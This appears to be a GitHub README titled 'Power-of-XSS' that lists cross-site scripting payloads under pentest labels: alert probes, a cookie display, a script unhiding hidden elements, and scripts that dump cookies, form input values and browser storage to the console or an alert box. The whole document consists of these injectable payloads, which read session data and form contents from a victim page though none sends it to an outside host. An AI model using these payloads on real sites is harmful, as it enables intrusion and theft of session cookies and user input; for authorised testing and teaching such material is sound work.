<img width="3780" height="1890" alt="XSS" src="https://github.com/user-attachments/assets/821da5de-e330-4fbb-9eb9-2100bc4c21da" />

# Power-of-XSS

# 1. Simple Verification
```bash
<script>alert('XSS')</script>
```
```bash
<script>alert(document.domain)</script>
```
# 2. Cookie Extraction
```bash
<script>alert('🍪 COOKIES: '+document.cookie)</script>
```
# 3. Reveal Hidden Elements & Debug
```bash
<script>
document.querySelectorAll('*').forEach(el => {
    let s = getComputedStyle(el);
    if (s.display === 'none' || s.visibility === 'hidden') {
        el.style.cssText = 'display:block!important;visibility:visible!important;background:yellow!important;border:2px solid red!important;position:relative;z-index:99999;';
    }
});
alert(document.querySelectorAll('[style*="display:none"],[style*="visibility:hidden"],.hidden').length + ' HIDDEN ELEMENTS REVEALED!');
</script>
```
# 4. Browser Console Dump (Basic)
```bash
<script>
console.clear();
console.log('%c🔥 PENTEST LOOT', 'font-size:20px');
console.log('Domain:', location.host);
console.log('Cookies:', document.cookie);
console.table(Array.from(document.querySelectorAll('input[name],textarea[name]')).map(i => ({
    name: i.name || i.id,
    value: i.value,
    type: i.type
})));
console.log('Storage:', {
    localStorage,
    sessionStorage
});
alert('📊 FULL DUMP IN CONSOLE (F12)');
</script>
```
# 7. Full Disclosure Alert (Comprehensive)
```bash
<script>
alert("🔥 PENTEST FULL DISCLOSURE 🔥\n\nDOMAIN: " + location.host + "\nPATH: " + location.pathname + "\nCOOKIES:\n" + document.cookie + "\n\nFORMS: " + document.forms.length + "\nPASSWORDS: " + document.querySelectorAll('input[type=password]').length + "\nHIDDEN: " + document.querySelectorAll('input[type=hidden]').length + "\n\nSTORAGE:\n" + Object.keys(localStorage).join('\n') + "\n" + Object.keys(sessionStorage).join('\n') + "\n\nFORM DATA:\n" + Array.from(document.querySelectorAll('input[name],textarea[name]')).slice(0, 20).map(function(i) {
    return i.name + ": '" + i.value.substring(0, 40) + "'"
}).join("\n"))
</script>
```
